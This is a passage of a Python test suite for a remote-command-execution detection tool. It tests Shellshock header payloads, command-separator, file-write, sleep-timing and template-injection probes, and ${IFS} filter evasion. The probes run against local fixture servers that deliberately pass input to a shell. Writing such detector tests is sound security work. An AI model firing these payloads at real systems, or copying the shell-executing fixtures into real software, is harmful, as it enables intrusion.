            # And the payload that was sent is still the function definition,
            # so `blocked` is a statement about the shape the shape intended.
            self.assertTrue(rows[0]["payload"].startswith("() {"), rows[0])

    def test_an_evadable_probe_is_still_retried(self):
        # The near neighbour for the guard itself: a blanket `return None` in
        # `_escalate` would pass the test above and silently remove the rung
        # for every shape. Driven through the engine rather than asserted on
        # the flag, because the flag is what is being checked.
        import random as _random
        rec = make_record(environment="unix", context="raw")
        refused = rcekit.Probe(payload="; echo RKONE$((2+3))RKTWO",
                               expected="RKONE5RKTWO", forbidden="$((2+3))")
        unevadable = rcekit.Probe(payload="() { :;}; echo RKONE$((2+3))RKTWO",
                                  expected="RKONE5RKTWO", forbidden="$((2+3))",
                                  carrier="shellshock", evadable=False)
        meth = ReflectedMath(self.gen, {"evade": "high"})
        self.gen.config_evade = "high"
        with local_target(self._signature_filter_route) as base:
            before = self.gen.escalated_probes
            delivery = rcekit.SingleRequestDelivery(
                self.gen, base + "/cgi-bin/status", "GET", None,
                ["User-Agent: FUZZ"], "query_value", "raw")
            self.gen._escalate(meth, refused, rec, delivery, 10.0, 200)
            retried = self.gen.escalated_probes - before
            before = self.gen.escalated_probes
            held = self.gen._escalate(meth, unevadable, rec, delivery, 10.0, 200)
            not_retried = self.gen.escalated_probes - before
        self.assertGreater(retried, 0, "an evadable probe must still climb")
        self.assertEqual(not_retried, 0)
        self.assertIsNone(held)

    def test_a_cookie_crumb_cannot_carry_the_prefix(self):
        # The docs claimed a cookie crumb was a carrier for this shape and it
        # is not: `HTTP_COOKIE` is the whole `Cookie` header, an enumerated
        # crumb keeps its name, and the value the parser sees begins
        # `session=() { :;};`. Pinned so the claim cannot come back.
        raw = ("GET /cgi-bin/x HTTP/1.1\r\nHost: t.example\r\n"
               "Cookie: session=abc123; theme=dark\r\n"
               "User-Agent: Mozilla/5.0\r\n\r\n")
        req = parse_raw_request(raw)
        points = rcekit.enumerate_injection_points(req, thorough=True)
        crumb = next(p for p in points if p.kind == "cookie")
        placed = rcekit.place_injection_point(
            req["target"], [list(h) for h in req["headers"]],
            req.get("body", ""), crumb, "() { :;}; echo; echo; echo RKA")
        cookie_value = next(v for n, v in placed[1] if n.lower() == "cookie")
        self.assertFalse(cookie_value.startswith("() {"), cookie_value)
        self.assertIn("session=() {", cookie_value)
        # Nor is there a whole-header point to use instead: `Cookie` is
        # excluded in favour of its crumbs, which is the addressable unit.
        self.assertIn("cookie", rcekit.NON_INJECTABLE_HEADERS)
        self.assertEqual([p.name for p in points
                          if p.kind == "header" and p.name.lower() == "cookie"], [])
        # The near neighbour, and the reason the shape exists: a header point
        # *does* carry it as the value's own first bytes.
        header_point = next(p for p in points if p.kind == "header")
        placed = rcekit.place_injection_point(
            req["target"], [list(h) for h in req["headers"]],
            req.get("body", ""), header_point, "() { :;}; echo; echo; echo RKA")
        value = next(v for n, v in placed[1]
                     if n.lower() == header_point.name.lower())
        self.assertTrue(value.startswith("() {"), value)

    def _cgi_route(self, executes):
        """A CGI endpoint behind a bash that parses its own environment.

        `executes` is the /vuln vs /reflect switch. The vulnerable half models
        what a vulnerable bash does and what the server does with the result:
        the text after the function definition runs *before* the script writes
        a byte, so its output arrives where the response headers belong, and
        an output with no blank line in it is a malformed header block."""
        def route(method, path, params, headers, body):
            agent = headers.get("User-Agent", "")
            script = "<html>status ok</html>"
            if not executes:
                # /reflect: the header is echoed and never run.
                return 200, "User-Agent: " + agent + script
            if not agent.startswith("() {"):
                return 200, script
            trailing = agent.split("}", 1)[1].lstrip("; ")
            pipe = sh_popen(trailing + " 2>&1")
            out = pipe.read()
            pipe.close()
            _headers, blank, rendered = out.partition(chr(10) + chr(10))
            if not blank:
                return 500, "malformed header from script"
            return 200, rendered + script
        return route

    def test_the_fixture_discards_a_proof_that_closes_no_header_block(self):
        # Guard the fixture before trusting the test below it. A payload
        # without `echo; echo;` must come back 500 with the value gone, or the
        # end-to-end test would pass for a shape missing the one part of it
        # that is not obvious.
        import urllib.error
        import urllib.request
        with local_target(self._cgi_route(True)) as base:
            for core, expected_status, carried in (
                    ("() { :;}; echo RKMARKER", 500, False),
                    ("() { :;}; echo; echo; echo RKMARKER", 200, True)):
                req = urllib.request.Request(base + "/cgi-bin/x",
                                             headers={"User-Agent": core})
                try:
                    body = urllib.request.urlopen(req, timeout=10).read().decode()
                    status = 200
                except urllib.error.HTTPError as exc:
                    body, status = exc.read().decode(), exc.code
                self.assertEqual(status, expected_status, core)
                self.assertEqual("RKMARKER" in body, carried, core)

    def test_it_confirms_through_a_header_and_never_on_the_reflecting_half(self):
        rec = make_record(environment="unix", context="raw")
        with local_target(self._cgi_route(True)) as base:
            vuln = self.gen.run_detection(
                [rec], url=base + "/cgi-bin/status", methods=["reflected"],
                headers=["User-Agent: FUZZ"], timeout=10,
                config={"probe_depth": "quick"})
        confirmed = [r for r in vuln if r["verdict"] == "executed"]
        self.assertTrue(confirmed, "the Shellshock shape must confirm on a vulnerable CGI")
        self.assertTrue(all(r["tier"] == "executed" for r in confirmed))
        # Only the Shellshock shape can reach this sink: the application never
        # puts the header into a command, so a separator-led probe has nothing
        # to break out of. If another shape confirmed, the fixture would be
        # modelling plain command injection and this test would prove nothing.
        self.assertTrue(all(p.startswith("() {") for p in
                            (r.get("payload", "") for r in confirmed)), confirmed)

        with local_target(self._cgi_route(False)) as base:
            reflect = self.gen.run_detection(
                [rec], url=base + "/cgi-bin/status", methods=["reflected"],
                headers=["User-Agent: FUZZ"], timeout=10,
                config={"probe_depth": "quick"})
        self.assertFalse([r for r in reflect if r["verdict"] == "executed"],
                         "a target that only echoes the header must never confirm")


class RawRequestInputTestCase(unittest.TestCase):
    """Phase 2 — the `-r` raw HTTP request input layer. Each injection point is
    marked with FUZZ and routed into the existing verify/detect engine, which
    encodes it for the context it lands in."""

    def test_parse_raw_request_splits_line_headers_and_body(self):
        raw = "POST /api HTTP/1.1\r\nHost: t.example\r\nContent-Type: application/json\r\n\r\n{\"a\":1}"
        req = parse_raw_request(raw)
        self.assertEqual(req["method"], "POST")
        self.assertEqual(req["target"], "/api")
        self.assertEqual(req["host"], "t.example")
        self.assertEqual(req["body"], '{"a":1}')
        self.assertIn(["Content-Type", "application/json"], req["headers"])

    def test_trailing_newline_in_body_does_not_corrupt_last_param(self):
        # A request saved to a file (editor/heredoc) gains a trailing newline;
        # it must not attach to the last body parameter's value — that made
        # e.g. new2 = "test2\n" != new1 and broke form submissions.
        raw = ("POST /f HTTP/1.1\r\nHost: t.example\r\n"
               "Content-Type: application/x-www-form-urlencoded\r\n\r\nnew1=t&new2=t\n")
        self.assertEqual(parse_raw_request(raw)["body"], "new1=t&new2=t")
        _, _, data, _, _ = build_request_inputs(raw, param="new2")
        self.assertEqual(data, "new1=t&new2=FUZZ")
        # Every trailing newline is dropped; internal newlines are preserved.
        multi = "POST /a HTTP/1.1\r\nHost: t.example\r\n\r\nline1\nline2\n\n\n"
        self.assertEqual(parse_raw_request(multi)["body"], "line1\nline2")

    def test_query_param_marker_preserves_other_params(self):
        raw = "GET /lookup?host=example.com&x=1 HTTP/1.1\r\nHost: t.example\r\n\r\n"
        url, method, data, headers, injection = build_request_inputs(raw, param="host")
        self.assertEqual(url, "http://t.example/lookup?host=FUZZ&x=1")
        self.assertEqual(method, "GET")
        self.assertIsNone(data)
        self.assertIn("query param", injection)

    def test_json_field_marker(self):
        raw = ("POST /api HTTP/1.1\r\nHost: t.example\r\nContent-Type: application/json\r\n\r\n"
               '{"host": "a", "y": 2}')
        url, method, data, headers, injection = build_request_inputs(raw, param="host")
        self.assertEqual(method, "POST")
        self.assertIn('"host": "FUZZ"', data)
        self.assertIn('"y": 2', data)

    def test_form_body_and_cookie_and_header_markers(self):
        form = "POST /f HTTP/1.1\r\nHost: t.example\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\na=1&b=2"
        _, _, data, _, inj = build_request_inputs(form, param="b")
        self.assertEqual(data, "a=1&b=FUZZ")
        self.assertIn("body param", inj)

        cookie = "GET / HTTP/1.1\r\nHost: t.example\r\nCookie: sid=abc; role=user\r\n\r\n"
        _, _, _, headers, inj = build_request_inputs(cookie, param="role")
        self.assertIn("Cookie: sid=abc; role=FUZZ", headers)
        self.assertIn("cookie", inj)

        header = "GET / HTTP/1.1\r\nHost: t.example\r\nX-Api: key123\r\n\r\n"
        _, _, _, headers, inj = build_request_inputs(header, param="X-Api")
        self.assertIn("X-Api: FUZZ", headers)

    def test_inline_marker_and_scheme_inference(self):
        # `*` marks the point; Host on :443 infers https; Host/Content-Length dropped.
        raw = ("POST /api HTTP/1.1\r\nHost: t.example:443\r\nContent-Type: application/json\r\n"
               "Content-Length: 12\r\n\r\n{\"host\": \"*\"}")
        url, method, data, headers, injection = build_request_inputs(raw)
        self.assertTrue(url.startswith("https://t.example:443/api"))
        self.assertEqual(data, '{"host": "FUZZ"}')
        self.assertEqual(injection, "inline marker")
        self.assertFalse(any(h.lower().startswith(("host:", "content-length:")) for h in headers))

    def test_existing_fuzz_marker_is_respected(self):
        raw = "GET /q?a=FUZZ HTTP/1.1\r\nHost: t.example\r\n\r\n"
        url, _, _, _, injection = build_request_inputs(raw)
        self.assertEqual(url, "http://t.example/q?a=FUZZ")
        self.assertEqual(injection, "inline marker")

    def test_portless_host_stays_http_so_lab_targets_keep_working(self):
        # Lab ranges, CTF boxes and internal apps are routinely plain http on a
        # portless host. Defaulting those to https would leave the tool unable
        # to reach its most common targets out of the box, so the default holds
        # and the cleartext risk is surfaced by the CLI instead.
        raw = ("GET /q?a=FUZZ HTTP/1.1\r\nHost: dvwa.local\r\n"
               "Cookie: PHPSESSID=abc\r\n\r\n")
        url, _, _, _, _ = build_request_inputs(raw)
        self.assertTrue(url.startswith("http://"), url)

    def test_explicit_port_decides_the_scheme(self):
        for host, expected in (("t.example:443", "https"), ("t.example:80", "http"),
                               ("t.example:8080", "http"), ("10.0.0.5:8000", "http")):
            with self.subTest(host=host):
                raw = f"GET /q?a=FUZZ HTTP/1.1\r\nHost: {host}\r\n\r\n"
                url, _, _, _, _ = build_request_inputs(raw)
                self.assertTrue(url.startswith(expected + "://"), url)

    def test_request_scheme_override_wins_over_inference(self):
        raw = "GET /q?a=FUZZ HTTP/1.1\r\nHost: t.example\r\n\r\n"
        url, _, _, _, _ = build_request_inputs(raw, scheme="https")
        self.assertTrue(url.startswith("https://"), url)

    def test_missing_marker_and_missing_param_raise(self):
        with self.assertRaises(ValueError):
            build_request_inputs("GET /q?a=1 HTTP/1.1\r\nHost: t.example\r\n\r\n")
        with self.assertRaises(ValueError):
            build_request_inputs("GET /q?a=1 HTTP/1.1\r\nHost: t.example\r\n\r\n", param="nope")
        with self.assertRaises(ValueError):
            build_request_inputs("GET /q?a=* HTTP/1.1\r\n\r\n")  # no Host

    def test_raw_request_drives_detection_end_to_end(self):
        # A raw request marked with -p, routed through run_detection, confirms
        # against an executing sink — proving the -r layer feeds the engine.
        import http.server
        import os
        import socketserver
        import threading
        import urllib.parse as up

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                cmd = up.parse_qs(up.urlparse(self.path).query).get("host", [""])[0]
                out = sh_popen("echo " + cmd + " 2>&1").read()
                self.send_response(200)
                self.end_headers()
                try:
                    self.wfile.write(out.encode(errors="replace"))
                except BrokenPipeError:
                    pass

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            raw = (f"GET /vuln?host=example.com HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\n\r\n")
            url, method, data, headers, injection = build_request_inputs(raw, param="host")
            self.assertEqual(injection, "query param 'host'")
            gen = RCEKit()
            rec = make_record(environment="unix", context="raw")
            results = gen.run_detection([rec], url=url, methods=["reflected"],
                                        method=method, data=data, headers=headers)
            self.assertTrue([r for r in results if r["verdict"] == "executed"],
                            "the -r request must reach the sink and confirm execution")
        finally:
            server.shutdown()
            server.server_close()


class FileBasedTestCase(unittest.TestCase):
    """Phase 3 — the FileBased (self-OOB) detection method. Confirmation requires
    the target to WRITE a random token to a web-reachable file and then serve it
    back; a target that does not execute never produces the file, so it stays
    unconfirmed. State-changing, so every finding carries a cleanup command."""

    def setUp(self):
        self.gen = RCEKit()
        self.config = {"webroot": "/var/www/html", "web_base_url": "https://t.example"}

    def test_not_applicable_without_config(self):
        rec = make_record(environment="unix", context="raw")
        self.assertFalse(FileBased(self.gen).applicable(rec))
        self.assertTrue(FileBased(self.gen, self.config).applicable(rec))

    def test_build_probe_writes_token_and_carries_followup(self):
        import random as _random
        method = FileBased(self.gen, self.config)
        probe = method.build_probes(make_record(environment="unix", context="raw"),
                                    _random.Random(3))[0]
        self.assertIn("echo", probe.payload)
        self.assertIn("/var/www/html/", probe.payload)
        self.assertIn(probe.expected, probe.payload)  # the token is what gets written
        self.assertTrue(probe.followup["url"].startswith("https://t.example/"))
        self.assertIn("rm -f", probe.followup["cleanup"])

    def test_confirm_requires_the_token_in_the_fetched_file(self):
        method = FileBased(self.gen, self.config)
        probe = Probe(payload="; echo TOK123 > /var/www/html/x.txt", expected="TOK123",
                      followup={"url": "https://t.example/x.txt", "cleanup": "rm -f x"})
        # Fetched file contains the token -> confirmed.
        self.assertEqual(
            method.confirm(Observation(200, "ok", followup_body="TOK123\n"), probe).status,
            "executed")
        # File served but without the token (e.g. 404 body) -> negative.
        self.assertEqual(
            method.confirm(Observation(200, "ok", followup_body="not found"), probe).status,
            "negative")
        # Fetch failed entirely -> negative, never confirmed.
        self.assertEqual(
            method.confirm(Observation(200, "ok", followup_body=None), probe).status,
            "negative")
        # Token also present without the payload -> not attributable to execution.
        self.assertEqual(
            method.confirm(Observation(200, "ok", control_body="TOK123",
                                       followup_body="TOK123"), probe).status,
            "inconclusive")

    def test_file_based_end_to_end_writes_and_confirms(self):
        # /vuln executes the injected command (which writes the token file); any
        # other path serves files from the web root. A non-executing sink never
        # creates the file, so it stays unconfirmed.
        import http.server
        import os
        import pathlib
        import socketserver
        import tempfile
        import threading
        import urllib.parse as up

        webroot = shell_writable_dir()

        def make_handler(execute):
            class Handler(http.server.BaseHTTPRequestHandler):
                def log_message(self, *a):
                    pass

                def do_GET(self):
                    parsed = up.urlparse(self.path)
                    if parsed.path == "/vuln":
                        cmd = up.parse_qs(parsed.query).get("host", [""])[0]
                        if execute:
                            sh_popen("echo " + cmd + " 2>&1").read()
                        self.send_response(200)
                        self.end_headers()
                        self.wfile.write(b"ok")
                        return
                    served = pathlib.Path(webroot) / parsed.path.lstrip("/")
                    if served.is_file():
                        self.send_response(200)
                        self.end_headers()
                        self.wfile.write(served.read_bytes())
                    else:
                        self.send_response(404)
                        self.end_headers()
                        self.wfile.write(b"not found")
            return Handler

        def run(execute):
            server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), make_handler(execute))
            port = server.server_address[1]
            threading.Thread(target=server.serve_forever, daemon=True).start()
            try:
                rec = make_record(environment="unix", context="raw")
                return self.gen.run_detection(
                    [rec], url=f"http://127.0.0.1:{port}/vuln?host=FUZZ", methods=["file"],
                    config={"webroot": webroot, "web_base_url": f"http://127.0.0.1:{port}"})
            finally:
                server.shutdown()
                server.server_close()

        confirmed = [r for r in run(execute=True) if r["verdict"] == "executed"]
        self.assertTrue(confirmed, "an executing+serving sink must confirm file-based RCE")
        self.assertTrue(all(r.get("cleanup") for r in confirmed), "each finding needs a cleanup command")
        self.assertTrue(os.listdir(webroot), "the token file must actually be written")

        self.assertFalse([r for r in run(execute=False) if r["verdict"] == "executed"],
                         "a non-executing sink must never be confirmed")

    def test_methods_flag_file_requires_webroot(self):
        result = subprocess.run(
            [sys.executable, str(SCRIPT), "--verify-url", "http://127.0.0.1:9/x?q=FUZZ",
             "--methods", "file", "--acknowledge-consent"],
            cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=120)
        self.assertIn("--webroot", result.stdout)


class ParametricTimeTestCase(unittest.TestCase):
    """Phase 4 — hardened blind timing. A controlled 0/N/2N delay series must
    produce a linear response-time increase; jitter cannot fake it. Timing has
    no computed value, so it never reaches `executed` on its own (I2/I3).

    Its ceiling is `timing-sink`: proven, and about something narrower than
    execution — the target honoured a delay RCEKit injected. It reported
    `needs-review` until 3.0.0, which named the tool's confidence rather than
    the target's behaviour, for a regression with drift modelled out and the
    delay term held three standard errors clear of the residual."""

    def setUp(self):
        self.gen = RCEKit()
        self.method = ParametricTime(self.gen, {"time_base": 2.0, "time_repeats": 2})

    def _series(self, mapping):
        """A regression-phase series. Only ``regress`` probes are judged — the
        screen round exists to pick a separator, not to decide anything — and
        the samples are interleaved rather than grouped by delay so the request
        index does not stand in for the injected delay."""
        samples = [(delay, elapsed) for delay, elapseds in mapping.items()
                   for elapsed in elapseds]
        samples.sort(key=lambda pair: (pair[1] * 7919) % 13)
        return [(Probe(payload="x", expected="", delay_s=delay, phase="regress"),
                 Observation(status=200, body="", elapsed=elapsed))
                for delay, elapsed in samples]

    def test_tier_is_its_own_proven_tier_and_method_is_aggregate(self):
        self.assertEqual(self.method.tier, "timing-sink")
        self.assertTrue(self.method.aggregate)

    def test_the_ceiling_is_not_execution_and_not_a_confidence_word(self):
        """Both halves of the 3.0.0 rework, on the method it turns on.

        The tier must stay out of `executed` -- a delay honoured is not a shell
        honouring it -- and must stop naming a confidence for a measurement
        that has settled."""
        self.assertNotEqual(self.method.tier, rcekit.EXECUTION_TIER)
        self.assertNotEqual(self.method.tier, "needs-review")

    def test_screen_probes_cover_zero_and_n_per_separator(self):
        # Round one only screens: one 0s and one Ns probe per candidate
        # separator, so the expensive regression is never run through a
        # break-out that did not reach a shell.
        import random as _random
        probes = self.method.build_probes(make_record(environment="unix", context="raw"),
                                          _random.Random(1))
        self.assertTrue(all(p.phase == "screen" for p in probes))
        self.assertEqual(sorted({p.delay_s for p in probes}), [0.0, 2.0])
        self.assertTrue(all("sleep" in p.payload for p in probes))

    def test_regression_probes_cover_zero_n_and_two_n(self):
        import random as _random
        record = make_record(environment="unix", context="raw")
        screen = self.method.build_probes(record, _random.Random(1))
        # A separator that delayed by the injected amount unlocks round two.
        series = [(p, Observation(status=200, body="", elapsed=(p.delay_s or 0.0) + 0.1))
                  for p in screen]
        regression = self.method.next_probes(series)
        self.assertTrue(regression)
        self.assertTrue(all(p.phase == "regress" for p in regression))
        self.assertEqual(sorted({p.delay_s for p in regression}), [0.0, 2.0, 4.0])
        # ...all through one separator: a regression blends its probes into a
        # single measurement, so mixing break-outs would destroy the signal.
        self.assertEqual(len({p.separator for p in regression}), 1)

    def test_no_separator_delays_means_no_regression_is_run(self):
        # The screen runs in waves, so "nothing broke out" is only a conclusion
        # once every separator has been tried -- a sink that filters ';' and '|'
        # is exactly the case the sweep exists for.
        import random as _random
        record = make_record(environment="unix", context="raw")
        series, batch = [], self.method.build_probes(record, _random.Random(1))
        waves = 0
        while batch:
            waves += 1
            series += [(p, Observation(status=200, body="", elapsed=0.1)) for p in batch]
            batch = self.method.next_probes(series)
        self.assertGreater(waves, 1, "the held-back separators must still be screened")
        # None is the `raw` rung — a whole-command sink is screened alongside
        # the break-outs, so the timing method finds one without being told.
        self.assertEqual({p.separator for p, _ in series},
                         {"; ", "| ", "|| ", "&& ", "\n", None})
        self.assertFalse([p for p, _ in series if p.phase == "regress"])
        verdict = self.method.confirm_series(series)
        self.assertEqual(verdict.status, "negative")
        self.assertIn("no command separator produced a delay", verdict.evidence)

    def test_a_first_wave_hit_skips_the_rest_of_the_screen(self):
        # Each delayed screen probe costs a real sleep, so the separators held
        # back are never sent once one has already broken out.
        import random as _random
        record = make_record(environment="unix", context="raw")
        screen = self.method.build_probes(record, _random.Random(1))
        series = [(p, Observation(status=200, body="",
                                  elapsed=(p.delay_s or 0.0) + 0.05)) for p in screen]
        nxt = self.method.next_probes(series)
        self.assertTrue(nxt)
        self.assertTrue(all(p.phase == "regress" for p in nxt),
                        "a working separator must go straight to the regression")

    def test_confirm_series_linear_response_is_a_timing_sink(self):
        verdict = self.method.confirm_series(
            self._series({0: [0.10, 0.12], 2.0: [2.11, 2.09], 4.0: [4.12, 4.08]}))
        self.assertEqual(verdict.status, "timing-sink")
        # The evidence has to say what was proven, since the status no longer
        # says "review this". The old string opened "blind timing candidate".
        self.assertIn("honoured a delay", verdict.evidence)

    def test_latency_drift_is_not_mistaken_for_a_sleep(self):
        # A target that simply gets slower during the run -- progressive load, a
        # rate limiter backing off -- used to produce a textbook-perfect linear
        # fit while being entirely un-injectable, because the probes were fired
        # in ascending delay order and the delay was collinear with the request
        # index. Here every response time comes from the request order alone.
        series = []
        for i, delay in enumerate([2.0, 0.0, 4.0, 4.0, 0.0, 2.0, 0.0, 2.0, 4.0]):
            series.append((Probe(payload="x", expected="", delay_s=delay, phase="regress"),
                           Observation(status=200, body="", elapsed=1.0 * (i + 1))))
        verdict = self.method.confirm_series(series)
        self.assertEqual(verdict.status, "negative")
        self.assertIn("drift", verdict.evidence)

    def test_confirm_series_rejects_flat_jitter_and_nonmonotonic(self):
        flat = self.method.confirm_series(
            self._series({0: [0.10, 0.12], 2.0: [0.11, 0.13], 4.0: [0.10, 0.12]}))
        self.assertEqual(flat.status, "negative")
        jitter = self.method.confirm_series(
            self._series({0: [0.10, 0.12], 2.0: [3.9, 0.2], 4.0: [0.3, 0.25]}))
        self.assertEqual(jitter.status, "negative")
        nonmono = self.method.confirm_series(
            self._series({0: [0.1, 0.1], 2.0: [4.1, 4.0], 4.0: [2.1, 2.0]}))
        self.assertEqual(nonmono.status, "negative")

    def test_end_to_end_sleeping_sink_is_a_timing_sink_never_executed(self):
        # The sink sleeps for the injected `sleep N`; a linear response must be
        # reported `timing-sink`, never `executed`.
        import http.server
        import re as _re
        import socketserver
        import threading
        import time as _time
        import urllib.parse as up

        def make_handler(vulnerable):
            class Handler(http.server.BaseHTTPRequestHandler):
                def log_message(self, *a):
                    pass

                def do_GET(self):
                    cmd = up.parse_qs(up.urlparse(self.path).query).get("host", [""])[0]
                    match = _re.search(r"sleep ([0-9.]+)", cmd)
                    if vulnerable and match:
                        _time.sleep(float(match.group(1)))
                    self.send_response(200)
                    self.end_headers()
                    self.wfile.write(b"ok")
            return Handler

        def run(vulnerable):
            server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), make_handler(vulnerable))
            port = server.server_address[1]
            threading.Thread(target=server.serve_forever, daemon=True).start()
            try:
                rec = make_record(environment="unix", context="raw", expected_channel="timing")
                return self.gen.run_detection(
                    [rec], url=f"http://127.0.0.1:{port}/x?host=FUZZ", methods=["time"],
                    config={"time_base": 0.6, "time_repeats": 2})
            finally:
                server.shutdown()
                server.server_close()

        vuln = run(vulnerable=True)
        self.assertTrue(vuln)
        self.assertEqual(vuln[0]["verdict"], "timing-sink")
        self.assertEqual(vuln[0]["tier"], "timing-sink")
        self.assertFalse([r for r in vuln if r["verdict"] == rcekit.EXECUTION_TIER],
                         "timing must never prove execution on its own")
        # And not under the candidate tier either, which is what it used to
        # report against this very sink.
        self.assertFalse([r for r in vuln if r["verdict"] == "needs-review"],
                         "a settled regression is not a candidate")

        flat = run(vulnerable=False)
        self.assertEqual(flat[0]["verdict"], "negative")


class EvalExprTestCase(unittest.TestCase):
    """Phase 5 — code/expression injection (SSTI, SpEL, OGNL, Groovy, raw eval).
    Inject a*b on random operands in each common template syntax and confirm the
    product appears while the literal a*b does not — the computed-value invariant
    for an expression evaluator."""

    def setUp(self):
        self.gen = RCEKit()
        self.method = EvalExpr(self.gen)

    def test_build_probes_cover_common_expression_syntaxes(self):
        import random as _random
        probes = self.method.build_probes(make_record(environment="python", context="raw", sink="ssti"),
                                          _random.Random(5))
        joined = " ".join(p.payload for p in probes)
        for delim in ("${", "{{", "#{", "%{", "<%=", "@("):
            self.assertIn(delim, joined)
        expr = next(p.forbidden for p in probes if not p.carrier)
        left, right = expr.split("*")
        for probe in probes:
            # expected is the product, and no payload ever hands the target its
            # own answer -- that is the whole oracle.
            self.assertNotIn(probe.expected, probe.payload)
            # Every payload is parameterised by this run's operands. `forbidden
            # in payload` used to stand in for that, but it only held while
            # every payload spelled the joined `a*b` out; a carrier for an
            # engine that multiplies through a filter writes
            # `{{ a | times: b }}` and never does.
            self.assertIn(left, probe.payload, probe.carrier or "bare")
            self.assertIn(right, probe.payload, probe.carrier or "bare")
        for probe in probes:
            if not probe.carrier:
                self.assertIn(probe.forbidden, probe.payload)

    def test_confirm_evaluation_vs_reflection_vs_boundary(self):
        import random as _random
        probe = self.method.build_probes(make_record(environment="python", context="raw"),
                                         _random.Random(5))[1]
        # Evaluated: product present, literal absent.
        self.assertEqual(
            self.method.confirm(Observation(200, f"= {probe.expected} =", control_body="x"), probe).status,
            "executed")
        # Reflected: literal echoed, product never produced.
        self.assertEqual(
            self.method.confirm(Observation(200, f"= {probe.forbidden} =", control_body="x"), probe).status,
            "negative")
        # Product embedded in a longer digit run must not match (digit boundary).
        self.assertEqual(
            self.method.confirm(Observation(200, f"id={probe.expected}00", control_body="x"), probe).status,
            "negative")
        # Present without the payload too -> inconclusive.
        self.assertEqual(
            self.method.confirm(Observation(200, probe.expected, control_body=probe.expected), probe).status,
            "inconclusive")

    def test_eval_end_to_end_against_evaluating_sink(self):
        # /ssti evaluates a bare `a*b` (or one wrapped in ${...}/{{...}}/...);
        # /reflect echoes input verbatim. EvalExpr must confirm on the former only.
        import http.server
        import re as _re
        import socketserver
        import threading
        import urllib.parse as up

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                parsed = up.urlparse(self.path)
                raw = up.parse_qs(parsed.query).get("q", [""])[0]
                self.send_response(200)
                self.end_headers()
                if parsed.path == "/ssti":
                    # Simulate an expression evaluator: strip common delimiters,
                    # then evaluate a pure `int*int` expression.
                    expr = _re.sub(r"^[\$#%@]?\(?\{*=?\s*|\s*\}*\)?%?>?\s*$", "", raw)
                    expr = expr.strip("${}#%@()<>= ")
                    match = _re.fullmatch(r"(\d+)\*(\d+)", expr)
                    out = str(int(match.group(1)) * int(match.group(2))) if match else raw
                else:
                    out = raw
                try:
                    self.wfile.write(out.encode(errors="replace"))
                except BrokenPipeError:
                    pass

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            rec = make_record(environment="python", context="raw", sink="ssti")
            evaluated = self.gen.run_detection(
                [rec], url=f"http://127.0.0.1:{port}/ssti?q=FUZZ", methods=["eval"])
            self.assertTrue([r for r in evaluated if r["verdict"] == "executed"],
                            "EvalExpr must confirm against an expression evaluator")
            reflected = self.gen.run_detection(
                [rec], url=f"http://127.0.0.1:{port}/reflect?q=FUZZ", methods=["eval"])
            self.assertFalse([r for r in reflected if r["verdict"] == "executed"],
                             "a target that only echoes input must never be confirmed")
        finally:
            server.shutdown()
            server.server_close()


class EvadeTestCase(unittest.TestCase):
    """Phase 6 — `--evade low`. Default is clean canonical payloads; `low` applies
    a single low-touch transform (${IFS} for spaces) to Unix shell command probes
    only, and never to the file-write redirect (which ${IFS} would break)."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def test_default_is_canonical_no_obfuscation(self):
        import random as _random
        probe = ReflectedMath(self.gen).build_probes(self.rec, _random.Random(1))[0]
        self.assertNotIn("${IFS}", probe.payload)
        self.assertIn(" ", probe.payload)

    def test_a_rung_does_not_change_what_is_built(self):
        """The rung is a retry for a refused probe, not a coating on the ladder.

        It used to substitute `${IFS}` into every probe at build time. Measured
        shape by shape against an unfiltered target that broke 8 shapes the
        canonical form executes and improved none, so the transform moved to
        where a filter actually refused something. What the ladder offers is
        the same at every rung now."""
        import random as _random
        for method, config in ((ReflectedMath, {}),
                               (ParametricTime, {"time_base": 2})):
            built = {}
            for rung in rcekit.EVASION_RUNGS:
                payloads = [p.payload for p in method(
                    self.gen, dict(config, evade=rung)).build_probes(
                        self.rec, _random.Random(1))]
                built[rung] = payloads
            with self.subTest(method=method.name):
                self.assertEqual(built["none"], built["low"])
                self.assertEqual(built["none"], built["high"])

    def test_the_rung_still_produces_a_space_free_payload_on_retry(self):
        # What `--evade low` is for, now applied where it is paid for.
        import random as _random
        probe = ReflectedMath(self.gen).build_probes(self.rec, _random.Random(1))[0]
        climbed = rcekit.evade_body(probe.payload, "low")
        self.assertIn("${IFS}", climbed)
        self.assertNotIn(" ", climbed)

    def test_file_write_stays_canonical_under_evade(self):
        import random as _random
        config = {"evade": "low", "webroot": "/var/www", "web_base_url": "http://t"}
        probe = FileBased(self.gen, config).build_probes(self.rec, _random.Random(1))[0]
        # The `>` redirect must not be broken by ${IFS}.
        self.assertNotIn("${IFS}", probe.payload)
        self.assertIn(" > ", probe.payload)

    def test_evade_low_still_confirms_against_shell_sink(self):
        import http.server
        import os
        import socketserver
        import threading
        import urllib.parse as up

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                cmd = up.parse_qs(up.urlparse(self.path).query).get("host", [""])[0]
                out = sh_popen("echo " + cmd + " 2>&1").read()
                self.send_response(200)
                self.end_headers()
                try:
                    self.wfile.write(out.encode(errors="replace"))
                except BrokenPipeError:
                    pass

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            results = self.gen.run_detection(
                [self.rec], url=f"http://127.0.0.1:{port}/vuln?host=FUZZ", methods=["reflected"],
                # `every`, because the carrier stop would otherwise end this
                # carrier as soon as a canonical shape confirms -- correctly,
                # since it has answered -- and the space-free shapes sit later
                # in the ladder. They are reached on the sink they are for: one
                # that refuses the canonical shapes, where nothing confirms
